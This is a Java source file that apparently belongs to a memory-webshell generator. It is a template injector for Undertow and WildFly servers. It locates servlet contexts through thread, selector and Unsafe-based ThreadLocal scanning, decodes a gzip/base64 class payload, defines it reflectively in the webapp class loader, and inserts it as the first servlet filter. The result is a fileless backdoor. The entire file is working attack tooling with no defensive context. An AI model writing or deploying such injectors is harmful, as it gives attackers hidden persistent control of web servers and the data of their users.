package com.reajason.javaweb.memshell.injector.undertow;

import javax.servlet.DispatcherType;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.PrintStream;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPInputStream;


/**
 * Undertow RawWebSocket 注入器：在 Filter 注入的基础上先按
 * {@code <shellClassName>$RawWsHelper} defineClass helper，再实例化 shell。
 *
 * @author ReaJason
 */
public class UndertowRawWsInjector {
    private static String msg = "";
    private static boolean ok = false;

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getHelperBase64String() {
        return "{{helperBase64Str}}";
    }

    public UndertowRawWsInjector() {
        if (ok) {
            return;
        }
        boolean injected = false;
        Set<Object> contexts = null;
        try {
            contexts = getContext();
        } catch (Throwable throwable) {
            msg += "context error: " + getErrorMessage(throwable);
        }
        if (contexts == null || contexts.isEmpty()) {
            msg += "context not found";
        } else {
            for (Object context : contexts) {
                try {
                    msg += ("context: [" + getContextRoot(context) + "] ");
                    Object shell = getShell(context);
                    inject(context, shell);
                    msg += "[" + getUrlPattern() + "] ready\n";
                    injected = true;
                } catch (Throwable e) {
                    msg += "failed " + getErrorMessage(e) + "\n";
                }
            }
        }
        ok = injected;
        System.out.println(msg);
    }

    @SuppressWarnings("all")
    private String getContextRoot(Object context) {
        String r = null;
        try {
            r = (String) invokeMethod(context, "getContextPath", null, null);
        } catch (Exception ignored) {
        }
        String c = context.getClass().getName();
        if (r == null) {
            return c;
        }
        if (r.isEmpty()) {
            return c + "(/)";
        }
        return c + "(" + r + ")";
    }

    /**
     * 请求线程优先使用当前线程绑定的 ServletRequestContext。非请求线程从 XNIO worker
     * 的 selector 反查监听通道，再沿 {@code OpenListener -> rootHandler -> Deployment}
     * 找到 ServletContextImpl；对象图不可用时，扫描在途请求线程的 ThreadLocalMap。
     */
    @SuppressWarnings("Duplicates")
    public Set<Object> getContext() throws Exception {
        Set<Object> contexts = new HashSet<Object>();
        Object context = getContextFromCurrentRequest();
        if (context != null) {
            contexts.add(context);
            return contexts;
        }
        for (Thread thread : Thread.getAllStackTraces().keySet()) {
            if (!"org.xnio.nio.WorkerThread".equals(thread.getClass().getName())) {
                continue;
            }
            scanWorkerSelector(thread, contexts);
        }
        if (contexts.isEmpty()) {
            contexts.addAll(getContextFromRequestThreads());
        }
        return contexts;
    }

    private Object getContextFromCurrentRequest() {
        try {
            ClassLoader classLoader = Thread.currentThread().getContextClassLoader();
            if (classLoader == null) {
                classLoader = getClass().getClassLoader();
            }
            Class<?> requestContextClass = classLoader.loadClass(
                    "io.undertow.servlet.handlers.ServletRequestContext");
            Object requestContext = invokeMethod(requestContextClass, "current", null, null);
            if (requestContext != null) {
                return invokeMethod(requestContext, "getCurrentServletContext", null, null);
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    private void scanWorkerSelector(Thread workerThread, Set<Object> contexts) {
        Object selector = getFieldValueQuietly(workerThread, "selector");
        if (!(selector instanceof java.nio.channels.Selector)) {
            return;
        }
        try {
            for (java.nio.channels.SelectionKey key : ((java.nio.channels.Selector) selector).keys()) {
                Object context = getContextFromKey(key);
                if (context != null) {
                    contexts.add(context);
                }
            }
        } catch (Throwable ignored) {
        }
    }

    private Object getContextFromKey(java.nio.channels.SelectionKey key) {
        try {
            // 服务端监听 socket 的 attachment 是 NioTcpServerHandle；UDP/已接受连接不是。
            Object handle = key.attachment();
            if (handle == null || !"org.xnio.nio.NioTcpServerHandle".equals(handle.getClass().getName())) {
                return null;
            }
            Object server = getFieldValueQuietly(handle, "server");
            if (server == null) {
                return null;
            }
            Object listener = invokeMethod(server, "getAcceptListener", null, null);
            return findServletContext(listener, new java.util.IdentityHashMap<Object, Boolean>(), 0);
        } catch (Throwable ignored) {
            return null;
        }
    }

    /**
     * SSL / ALPN / ProxyProtocol 都会在真正的 HttpOpenListener 外再包一层，
     * 所以对 OpenListener、lambda、HttpHandler 做有界 BFS 统一穿透。
     */
    private Object findServletContext(Object object, java.util.IdentityHashMap<Object, Boolean> visited, int depth) {
        if (object == null || depth > 12 || visited.size() > 4096
                || visited.put(object, Boolean.TRUE) != null) {
            return null;
        }
        Class<?> clazz = object.getClass();
        String className = clazz.getName();
        if ("io.undertow.servlet.spec.ServletContextImpl".equals(className)) {
            return object;
        }
        if ("io.undertow.servlet.handlers.ServletInitialHandler".equals(className)
                || "io.undertow.servlet.core.DeploymentImpl".equals(className)) {
            Object context = getFieldValueQuietly(object, "servletContext");
            if (context != null) {
                return context;
            }
        }
        if ("org.wildfly.extension.undertow.Host".equals(className)) {
            // Host.deployments 位于通用深度限制的边缘，直接从 Deployment 读取上下文。
            try {
                Iterable<?> deployments = (Iterable<?>) invokeMethod(object, "getDeployments", null, null);
                for (Object deployment : deployments) {
                    Object context = invokeMethod(deployment, "getServletContext", null, null);
                    if (context != null) {
                        return context;
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        if (object instanceof java.util.Map) {
            for (Object value : ((java.util.Map<?, ?>) object).values()) {
                Object context = findServletContext(value, visited, depth + 1);
                if (context != null) {
                    return context;
                }
            }
            return null;
        }
        if (object instanceof Iterable) {
            for (Object value : (Iterable<?>) object) {
                Object context = findServletContext(value, visited, depth + 1);
                if (context != null) {
                    return context;
                }
            }
            return null;
        }
        if (clazz.isArray()) {
            if (!clazz.getComponentType().isPrimitive()) {
                for (Object value : (Object[]) object) {
                    Object context = findServletContext(value, visited, depth + 1);
                    if (context != null) {
                        return context;
                    }
                }
            }
            return null;
        }
        if (object instanceof ClassLoader
                || className.startsWith("java.") || className.startsWith("javax.")
                || className.startsWith("jdk.") || className.startsWith("sun.")
                || className.startsWith("com.sun.")) {
            return null;
        }
        for (Class<?> current = clazz; current != null && current != Object.class; current = current.getSuperclass()) {
            for (Field field : current.getDeclaredFields()) {
                if (java.lang.reflect.Modifier.isStatic(field.getModifiers()) || field.getType().isPrimitive()) {
                    continue;
                }
                // 活跃连接和缓冲池不指向 handler，繁忙时会把 BFS 节点数撑满。
                String fieldName = field.getName();
                if ("connections".equals(fieldName) || "bufferPool".equals(fieldName)
                        || "parser".equals(fieldName) || "connectorStatistics".equals(fieldName)) {
                    continue;
                }
                try {
                    field.setAccessible(true);
                    Object context = findServletContext(field.get(object), visited, depth + 1);
                    if (context != null) {
                        return context;
                    }
                } catch (Throwable ignored) {
                }
            }
        }
        return null;
    }

    private Object getFieldValueQuietly(Object obj, String name) {
        try {
            return getFieldValue(obj, name);
        } catch (Throwable ignored) {
            return null;
        }
    }

    /**
     * 最后兜底：读取其他请求线程的 ThreadLocalMap，找在途的 ServletRequestContext。
     * 要求注入时至少有一个请求正在处理，且运行环境允许使用 sun.misc.Unsafe。
     */
    private Set<Object> getContextFromRequestThreads() {
        Set<Object> contexts = new HashSet<Object>();
        try {
            Object unsafe = getUnsafe();
            if (unsafe == null) {
                return contexts;
            }
            Method objectFieldOffset = unsafe.getClass().getMethod("objectFieldOffset", Field.class);
            Method getObject = unsafe.getClass().getMethod("getObject", Object.class, long.class);
            long threadLocalsOffset = (Long) objectFieldOffset.invoke(unsafe, Thread.class.getDeclaredField("threadLocals"));
            Class<?> threadLocalMapClass = Class.forName("java.lang.ThreadLocal$ThreadLocalMap");
            long tableOffset = (Long) objectFieldOffset.invoke(unsafe, threadLocalMapClass.getDeclaredField("table"));
            long valueOffset = -1L;
            for (Thread thread : Thread.getAllStackTraces().keySet()) {
                try {
                    Object threadLocals = getObject.invoke(unsafe, thread, threadLocalsOffset);
                    if (threadLocals == null) {
                        continue;
                    }
                    Object[] table = (Object[]) getObject.invoke(unsafe, threadLocals, tableOffset);
                    if (table == null) {
                        continue;
                    }
                    for (Object entry : table) {
                        if (entry == null) {
                            continue;
                        }
                        if (valueOffset == -1L) {
                            valueOffset = (Long) objectFieldOffset.invoke(unsafe, entry.getClass().getDeclaredField("value"));
                        }
                        Object value = getObject.invoke(unsafe, entry, valueOffset);
                        if (value == null
                                || !"io.undertow.servlet.handlers.ServletRequestContext".equals(value.getClass().getName())) {
                            continue;
                        }
                        Object context = invokeMethod(value, "getCurrentServletContext", null, null);
                        if (context != null) {
                            contexts.add(context);
                        }
                    }
                } catch (Throwable ignored) {
                }
            }
        } catch (Throwable ignored) {
        }
        return contexts;
    }

    private static Object getUnsafe() {
        try {
            Class<?> unsafeClass = Class.forName("sun.misc.Unsafe");
            Field field = unsafeClass.getDeclaredField("theUnsafe");
            field.setAccessible(true);
            return field.get(null);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private ClassLoader getWebAppClassLoader(Object context) throws Exception {
        try {
            return ((ClassLoader) invokeMethod(context, "getClassLoader", null, null));
        } catch (Exception e) {
            Object deploymentInfo = getFieldValue(context, "deploymentInfo");
            return ((ClassLoader) invokeMethod(deploymentInfo, "getClassLoader", null, null));
        }
    }

    @SuppressWarnings("all")
    private Object getShell(Object context) throws Exception {
        ClassLoader classLoader = getWebAppClassLoader(context);
        defineHelper(classLoader);
        Class<?> clazz = null;
        try {
            clazz = classLoader.loadClass(getClassName());
        } catch (Exception e) {
            byte[] clazzByte = gzipDecompress(decodeBase64(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
            defineClass.setAccessible(true);
            clazz = (Class<?>) defineClass.invoke(classLoader, clazzByte, 0, clazzByte.length);
        }
        msg += "[" + classLoader.getClass().getName() + "] ";
        return clazz.newInstance();
    }

    /**
     * helper 必须先于 shell 构造完成 define；shell 无参构造会按类名自行解析它。
     */
    @SuppressWarnings("all")
    private Class<?> defineHelper(ClassLoader classLoader) throws Exception {
        String helperName = getClassName() + "$RawWsHelper";
        try {
            return classLoader.loadClass(helperName);
        } catch (Throwable ignored) {
        }
        byte[] helperBytes = gzipDecompress(decodeBase64(getHelperBase64String()));
        Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass",
                String.class, byte[].class, int.class, int.class);
        defineClass.setAccessible(true);
        return (Class<?>) defineClass.invoke(classLoader, helperName, helperBytes, 0, helperBytes.length);
    }

    public void inject(Object context, Object filter) throws Exception {
        if (isInjected(context)) {
            return;
        }
        Class<?> filterInfoClass = context.getClass().getClassLoader().loadClass("io.undertow.servlet.api.FilterInfo");
        Object deploymentInfo = getFieldValue(context, "deploymentInfo");
        Object filterInfo = filterInfoClass.getConstructor(String.class, Class.class).newInstance(getClassName(), filter.getClass());
        invokeMethod(deploymentInfo, "addFilter", new Class[]{filterInfoClass}, new Object[]{filterInfo});
        Object deploymentImpl = getFieldValue(context, "deployment");
        Object managedFilters = invokeMethod(deploymentImpl, "getFilters", null, null);
        invokeMethod(managedFilters, "addFilter", new Class[]{filterInfoClass}, new Object[]{filterInfo});
        invokeMethod(deploymentInfo, "insertFilterUrlMapping", new Class[]{int.class, String.class, String.class, DispatcherType.class}, new Object[]{0, getClassName(), getUrlPattern(), DispatcherType.REQUEST});
        // invalidate cache
        invokeMethod(invokeMethod(deploymentImpl, "getServletPaths", null, null), "invalidate", null, null);
    }

    @SuppressWarnings("unchecked")
    public boolean isInjected(Object context) throws Exception {
        Map<String, Object> filters = (HashMap<String, Object>) getFieldValue(getFieldValue(context, "deploymentInfo"), "filters");
        if (filters != null) {
            for (Map.Entry<String, Object> filter : filters.entrySet()) {
                Class<?> filterClass = (Class<?>) getFieldValue(filter.getValue(), "filterClass");
                if (filterClass != null) {
                    if (filterClass.getName().equals(getClassName())) {
                        return true;
                    }
                }
            }
        }
        return false;
    }

    @Override
    public String toString() {
        return msg;
    }

    @SuppressWarnings("all")
    public static byte[] decodeBase64(String base64Str) throws Exception {
        Class<?> decoderClass;
        try {
            decoderClass = Class.forName("java.util.Base64");
            Object decoder = decoderClass.getMethod("getDecoder").invoke(null);
            return (byte[]) decoder.getClass().getMethod("decode", String.class).invoke(decoder, base64Str);
        } catch (Exception ignored) {
            decoderClass = Class.forName("sun.misc.BASE64Decoder");
            return (byte[]) decoderClass.getMethod("decodeBuffer", String.class).invoke(decoderClass.newInstance(), base64Str);
        }
    }

    @SuppressWarnings("all")
    public static byte[] gzipDecompress(byte[] compressedData) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzipInputStream = null;
        try {
            gzipInputStream = new GZIPInputStream(new ByteArrayInputStream(compressedData));
            byte[] buffer = new byte[4096];
            int n;
            while ((n = gzipInputStream.read(buffer)) > 0) {
                out.write(buffer, 0, n);
            }
            return out.toByteArray();
        } finally {
            if (gzipInputStream != null) {
                gzipInputStream.close();
            }
            out.close();
        }
    }

    @SuppressWarnings("all")
    public static Field getField(Object obj, String name) throws NoSuchFieldException, IllegalAccessException {
        for (Class<?> clazz = obj.getClass();
             clazz != Object.class;
             clazz = clazz.getSuperclass()) {
            try {
                return clazz.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {

            }
        }
        throw new NoSuchFieldException(obj.getClass().getName() + " Field not found: " + name);
    }


    @SuppressWarnings("all")
    public static Object getFieldValue(Object obj, String name) throws NoSuchFieldException, IllegalAccessException {
        try {
            Field field = getField(obj, name);
            field.setAccessible(true);
            return field.get(obj);
        } catch (NoSuchFieldException ignored) {
        }
        return null;
    }


    @SuppressWarnings("all")
    public static Object invokeMethod(Object obj, String methodName, Class<?>[] paramClazz, Object[] param) throws Exception {
        Class<?> clazz = (obj instanceof Class) ? (Class<?>) obj : obj.getClass();
        Method method = null;
        while (clazz != null && method == null) {
            try {
                if (paramClazz == null) {
                    method = clazz.getDeclaredMethod(methodName);
                } else {
                    method = clazz.getDeclaredMethod(methodName, paramClazz);
                }
            } catch (NoSuchMethodException e) {
                clazz = clazz.getSuperclass();
            }
        }
        if (method == null) {
            throw new NoSuchMethodException("Method not found: " + methodName);
        }
        method.setAccessible(true);
        return method.invoke(obj instanceof Class ? null : obj, param);
    }

    @SuppressWarnings("all")
    private String getErrorMessage(Throwable throwable) {
        PrintStream printStream = null;
        try {
            ByteArrayOutputStream outputStream = new ByteArrayOutputStream();
            printStream = new PrintStream(outputStream);
            throwable.printStackTrace(printStream);
            return outputStream.toString();
        } finally {
            if (printStream != null) {
                printStream.close();
            }
        }
    }
}
